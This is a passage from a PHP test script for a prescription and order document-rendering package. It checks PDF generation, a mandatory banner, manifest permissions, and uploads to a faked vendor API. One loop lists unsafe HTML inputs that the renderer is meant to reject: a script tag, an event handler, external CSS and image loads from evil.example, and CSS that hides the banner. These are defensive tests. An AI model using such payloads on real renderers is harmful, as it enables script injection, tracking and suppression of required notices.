    'order' => ['order_id' => 'ord-nonrx-1'],
    'test_action' => 'render_structured',
    'role' => 'prescription_pdf',
]);
$nonRxHandle = $nonRxRes->data()['first']['doc_handle'];
$nonRxPdf = (string) $nonRxHost->documentContents($nonRxHandle);
$check(
    str_starts_with($nonRxPdf, '%PDF-1.4')
    && str_contains($nonRxPdf, 'SYSTEM-GENERATED ORDER SUMMARY - NOT PRESCRIBER-SIGNED'),
    'non_prescription_order_includes_mandatory_banner',
);

// 8f. HTML rendering (safe HTML accepted; script / event handler / external CSS / banner override rejected)
$htmlHost = TestHost::forPackage($docPkg, $docsManifest);
$htmlRes = $htmlHost->dispatch('order.submit', [
    'order' => ['order_id' => 'ord-html-1'],
    'test_action' => 'render_html',
    'role' => 'packing_slip',
    'key' => 'packing-slip-1',
    'html' => '<style>h1 { font-size: 14pt; }</style><section><h1>Packing Slip</h1><p>Handle with care.</p></section>',
    'options' => ['paper' => 'a4', 'orientation' => 'landscape'],
]);
$htmlDoc = $htmlRes->data()['document'];
$check(
    str_starts_with($htmlDoc['doc_handle'], 'order-attachment:')
    && $htmlDoc['document_role'] === 'packing_slip'
    && $htmlDoc['document_key'] === 'packing-slip-1'
    && str_starts_with((string) $htmlHost->documentContents($htmlDoc['doc_handle']), '%PDF-1.4'),
    'render_html_pdf_safe_succeeds',
);
foreach ([
    'script_tag' => '<div><script>alert(1)</script></div>',
    'event_handler' => '<div onclick="evil()">Click</div>',
    'css_import' => '<style>@import url("https://evil.example/a.css");</style><p>Hi</p>',
    'css_url' => '<style>body { background: url(https://evil.example/pixel.png); }</style><p>Hi</p>',
    'img_tag' => '<img src="https://evil.example/x.png"><p>Hi</p>',
    'banner_override' => '<style>.uniscript-mandatory-banner { display: none; }</style><p>Hi</p>',
] as $unsafeLabel => $unsafeHtml) {
    $reject(static fn () => $htmlHost->dispatch('order.submit', [
        'order' => ['order_id' => 'ord-html-bad'],
        'test_action' => 'render_html',
        'role' => 'packing_slip',
        'html' => $unsafeHtml,
    ]), 'render_html_rejects_unsafe:'.$unsafeLabel);
}

// 8g. Manifest permissions, key conflict, and max_documents_per_order enforcement
$noGenHost = TestHost::forPackage($docPkg, ['package_id' => 'uniscript/no-gen', 'documents' => ['allow_package_pdf_generation' => false, 'allowed_document_roles' => []]]);
$reject(static fn () => $noGenHost->dispatch('order.submit', ['order' => ['order_id' => 'ord-ng'], 'test_action' => 'render_structured', 'role' => 'order_cover_sheet']), 'render_rejected_when_manifest_disallows_generation');

$narrowRoleHost = TestHost::forPackage($docPkg, ['package_id' => 'uniscript/narrow', 'documents' => ['allow_package_pdf_generation' => true, 'allowed_document_roles' => ['order_cover_sheet']]]);
$reject(static fn () => $narrowRoleHost->dispatch('order.submit', ['order' => ['order_id' => 'ord-nr'], 'test_action' => 'render_structured', 'role' => 'packing_slip']), 'render_rejected_for_disallowed_role');

$conflictHost = TestHost::forPackage($docPkg, $docsManifest);
$reject(static fn () => $conflictHost->dispatch('order.submit', ['order' => ['order_id' => 'ord-conf'], 'test_action' => 'render_key_conflict']), 'render_rejected_on_document_key_role_conflict');

$limitHost = TestHost::forPackage($docPkg, $docsManifest); // max_documents_per_order = 2
$reject(static fn () => $limitHost->dispatch('order.submit', ['order' => ['order_id' => 'ord-lim'], 'test_action' => 'render_over_limit']), 'render_rejected_over_max_documents_per_order');

$directHost = TestHost::forPackage($docPkg, $docsManifest);
$directRes = $directHost->dispatch('order.submit', ['order' => ['order_id' => 'ord-direct'], 'test_action' => 'render_direct']);
$check(
    str_starts_with($directRes->data()['flat']['doc_handle'], 'order-attachment:')
    && $directRes->data()['flat']['document_role'] === 'fulfillment_packet'
    && $directRes->data()['flat']['document_key'] === 'direct-flat'
    && str_starts_with($directRes->data()['nested']['doc_handle'], 'order-attachment:')
    && $directRes->data()['nested']['document_role'] === 'packing_slip'
    && $directRes->data()['nested']['document_key'] === 'direct-nested'
    && count($directHost->renderedDocuments()) === 2,
    'render_pdf_direct_flat_and_nested_builder',
);

// 8h. End-to-end TestHost http.send resolves BOTH {{doc_base64:order-attachment:<uuid>}} AND multipart doc_handle!
$e2eDocHost = TestHost::forPackage($docPkg, $docsManifest)
    ->fakeHttp([
        'POST https://api.vendor.example/v2/orders' => TestHost::jsonResponse(['ok' => true], 201),
        'POST https://api.vendor.example/v2/orders/upload' => TestHost::jsonResponse(['uploaded' => true], 200),
    ]);
$e2eRes = $e2eDocHost->dispatch('order.submit', ['order' => ['order_id' => 'ord-e2e-doc']]);
$e2eRes->assertKind('remote_acceptance');
$rxHandle = $e2eRes->data()['rx']['doc_handle'];
$coverHandle = $e2eRes->data()['cover']['doc_handle'];
$rxBytes = (string) $e2eDocHost->documentContents($rxHandle);
$coverBytes = (string) $e2eDocHost->documentContents($coverHandle);
$check($e2eRes->data()['rx']['source'] === 'system_generated' && $e2eRes->data()['rx']['system_generated'] === true, 'e2e_resolve_generates_system_rx_pdf');
$e2eDocHost->assertHttpSent('POST', 'https://api.vendor.example/v2/orders', static fn (array $call): bool => ($call['hydrated_body']['rx_base64'] ?? null) === base64_encode($rxBytes) && in_array($rxHandle, $call['document_handles'] ?? [], true));
$e2eDocHost->assertHttpSent('POST', 'https://api.vendor.example/v2/orders/upload', static function (array $call) use ($coverHandle, $coverBytes): bool {
    $parts = $call['hydrated_body'] ?? [];

    return is_array($parts)
        && ($parts[0]['name'] ?? null) === 'order_id'
        && ($parts[0]['contents'] ?? null) === 'ord-e2e-doc'
        && ($parts[1]['name'] ?? null) === 'cover_pdf'
        && ($parts[1]['doc_handle'] ?? null) === $coverHandle
        && ($parts[1]['filename'] ?? null) === 'cover.pdf'
        && ($parts[1]['contents'] ?? null) === $coverBytes
        && ($parts[1]['headers']['Content-Type'] ?? null) === 'application/pdf'
        && in_array($coverHandle, $call['document_handles'] ?? [], true);
});
$assertions += 2;

echo json_encode(['result' => 'passed', 'assertions' => $assertions], JSON_THROW_ON_ERROR)."\n";
